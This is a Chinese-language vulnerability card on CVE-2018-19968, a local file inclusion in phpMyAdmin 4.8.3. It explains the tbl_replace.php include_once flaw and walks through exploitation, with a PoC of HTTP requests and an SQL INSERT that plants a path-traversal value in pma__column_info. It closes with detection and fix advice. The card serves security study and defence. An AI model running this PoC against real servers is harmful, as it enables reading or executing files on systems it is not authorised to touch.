---
id: web-php-file-inclusion-phpmyadmin-column-info-input-transformation-include-lfi
title: phpMyAdmin 4.8.3 转换配置 input_transformation 经 pma__column_info 注入 tbl_replace.php include_once 的本地文件包含
type: scenario
domain: web
path: web/php/file-inclusion
technique: phpmyadmin-column-info-input-transformation-include-lfi
tags:
- php
- phpmyadmin
- file-inclusion
- lfi
- configuration-poisoning
- transformation
cve:
- CVE-2018-19968
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
affected_versions: phpMyAdmin 4.8.3（4.8.4 修复）
verification:
  verified_by: V1305
  verified_at: '2026-12-15T18:32:14+08:00'
  notes: 已对照原文核对：4.8.3 tbl_replace.php include_once input_transformation 链、chk_rel.php fixall_pmadb=1 会话配置、INSERT pma__column_info 与触发参数均与原文一致；CVE-2018-19968 为按修复版本的知识补充，原文未写编号；未实测复现。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-phpmyadmin-column-info-input-transformation-include-lfi/
draft: false
kb_aliases:
- CVE-2018-19968
- phpMyAdmin 4.8.3 文件包含
- input_transformation 文件包含
- pma__column_info LFI
- fixall_pmadb
---

## 一句话结论

phpMyAdmin 4.8.3 的 `tbl_replace.php` 会把 `pma__column_info` 表里可控的 `input_transformation` 字段直接拼到 `libraries/classes/Plugins/Transformations/` 后面做 `include_once`，攻击者先用 `chk_rel.php?fixall_pmadb=1&db=<库>` 把会话中的配置库指向自己的库并生成 `pma__*` 表，再插入一行 `input_transformation='../../../../a.txt'` 的数据，最后访问 `tbl_replace.php` 即可通过路径穿越包含任意本地文件。

## 原理

- 触发点在 4.8.3 的 `tbl_replace.php`（约 224 行）：
  ```php
  $filename = 'libraries/classes/Plugins/Transformations/'
      . $mime_map[$column_name]['input_transformation'];
  if (is_file($filename)) {
      include_once $filename;
      ...
  }
  ```
  `input_transformation` 来自 `$mime_map`，是数据库里的配置值，未做任何路径校验即拼进 include 路径。
- `$mime_map = Transformations::getMIME($GLOBALS['db'], $GLOBALS['table'])`：`db`/`table` 来自 GET 参数，但只作为 SQL 的 `WHERE db_name = '...' AND table_name = '...'` 条件；真正的查询库表是 `$cfgRelation['db']` 与 `$cfgRelation['column_info']`（默认 `pma__column_info`）。查询条件为 `mimetype != '' OR transformation != '' OR transformation_options != '' OR input_transformation != '' OR input_transformation_options != ''`，结果按 `column_name` 作为数组键返回。
- `$cfgRelation` 来自 `Relation::getRelationsParam()` → `$_SESSION['relation'][$GLOBALS['server']]`。要让其中 `db` 指向攻击者的库：先访问 `chk_rel.php?fixall_pmadb=1&db=ceshi1`，它执行 `if (isset($_REQUEST['fixall_pmadb'])) { $relation->fixPmaTables($GLOBALS['db']); }`（`$GLOBALS['db']` 来自 GET）。`fixPmaTables($db, $create = true)` 在该库中自动创建缺失的 `pma__*` 表（`getDefaultPmaTableNames` + `tryQuery($createQueries[$table])`），然后设 `$GLOBALS['cfg']['Server']['pmadb'] = $db` 并把 `checkRelationsParam()` 的结果写入 `$_SESSION['relation'][$GLOBALS['server']]`，其中 `$cfgRelation['db'] = $GLOBALS['cfg']['Server']['pmadb']`。若不走这一步，会话为空时 `getRelationsParam()` 会重算，`pmadb` 为 false 导致查询失败。
- `$column_name` 来自 `$_REQUEST['fields_name']['multi_edit'][$rownumber]` 的值；`$rownumber` 来自 `$loop_array` 的键，而 `getParamsForUpdateOrInsert()` 在存在 `$_REQUEST['where_clause']` 时直接把它作为 `$loop_array`——因此 `where_clause` 与 `fields_name` 都完全可控。
- 串起整条链：`where_clause[abcd]=junk` → `$rownumber = 'abcd'`；`fields_name[multi_edit][abcd][] = 4` → `$column_name = '4'`；`db=2&table=3` 匹配到插入行的 `db_name='2'`、`table_name='3'`，取出 `column_name='4'` 对应的 `$mime_map['4']['input_transformation'] = '../../../../../../../../a.txt'`，拼出 `libraries/classes/Plugins/Transformations/../../../../../../../../a.txt`，`is_file()` 为真后 `include_once` 成功。
- 包含之后 `Transformations::getClassName($filename)` 按路径生成类名失败（原文报错 `Class 'PhpMyAdmin\Plugins\Transformations\..\..\a.txt' not found`），该报错恰好证明文件已被包含；被包含的文本文件内容会在页面输出，若目标是含 PHP 代码的文件则会被执行。
- 4.8.4 的修复：删除了 `include_once $filename;` 这一行（改为按类名加载/自动加载，不再直接 include 配置值拼出的路径）。

## 触发条件

- phpMyAdmin 4.8.3（原文明确标注 4.8.3 仍存在、4.8.4 修复）。
- 已登录 phpMyAdmin 且对某数据库有建库/建表/写入权限（原文流程从创建数据库并按 UI 造 `pma__` 表开始）。
- 目标文件在服务器上真实存在（`is_file` 校验）且 Web 进程可读；`input_transformation` 中的 `../` 层数要能从 `libraries/classes/Plugins/Transformations/` 上穿到目标路径（到 phpMyAdmin 根需 4 层 `../`，再继续）。

## 利用步骤

1. 登录 phpMyAdmin，创建一个数据库（原文为 `ceshi1`）。
2. 访问 `/chk_rel.php?fixall_pmadb=1&db=ceshi1`：在 `ceshi1` 中自动建出 `pma__bookmark`、`pma__column_info`、`pma__history` 等表，并把会话中的配置库设为 `ceshi1`。
3. 向 `ceshi1.pma__column_info` 插入一行，`column_name` 任意可控（原文用 `4`），`input_transformation` 填目标文件的相对穿越路径（如 `../../../../../../../../a.txt`），其余非空字段用于满足 `getMIME` 的 WHERE 条件。
4. 访问 `/tbl_replace.php?fields_name[multi_edit][abcd][]=4&where_clause[abcd]=junk&table=3&db=2`（`db`/`table` 对应第 3 步插入行的 `db_name`/`table_name`，`multi_edit` 里的 `4` 对应 `column_name`）。
5. 观察页面：`include_once` 成功，目标文件内容被输出（原文页面出现 "phpmyadmin 4.8.3 LOCAL FILE INCLUSION test" 与 `Class '...a.txt' not found` 报错）。

## PoC

```http
GET /chk_rel.php?fixall_pmadb=1&db=ceshi1 HTTP/1.1
Host: target
Cookie: phpMyAdmin=<session>
```

```sql
INSERT INTO `pma__column_info`
(`id`, `db_name`, `table_name`, `column_name`, `comment`, `mimetype`, `transformation`, `transformation_options`, `input_transformation`, `input_transformation_options`)
VALUES (1,'2','3','4','5','6','7','8','../../../../../../../../a.txt','10');
```

```http
GET /tbl_replace.php?fields_name[multi_edit][abcd][]=4&where_clause[abcd]=junk&table=3&db=2 HTTP/1.1
Host: target
Cookie: phpMyAdmin=<session>
```

## 变体与关联

- 同产品另一处文件包含（index.php `target` 参数白名单绕过）见 [[web-php-file-inclusion-phpmyadmin-cve-2018-12613-target-lfi-rce]]；两者入口与校验机制不同，本卡是「配置库可控字段拼路径 + include_once」。
- 本链的「把配置文件/数据库配置值当 include 路径」思路可推广到审计：凡是拼接数据库可写字段进 `include`/`require` 且仅做 `is_file` 检查的地方，都可用路径穿越读取/执行任意文件。
- 需要的 `chk_rel.php?fixall_pmadb=1` 会话设置步骤本身说明 `$GLOBALS['db']` 等 GET 值可直接影响配置库指向，是链中不可省略的前置步骤。

## 检测与防御

- 检测：访问日志出现 `chk_rel.php?fixall_pmadb` 且带异常 `db`；`pma__column_info.input_transformation` 出现 `../`；`tbl_replace.php` 请求中 `where_clause`/`fields_name` 数组键异常（如 `abcd`）。
- 防御：升级 phpMyAdmin 4.8.4+；不要对配置库返回的路径直接 `include`，改为白名单枚举 + 类名加载；限制 `pma__*` 表/配置库的写入权限；`open_basedir` 限定可包含范围。
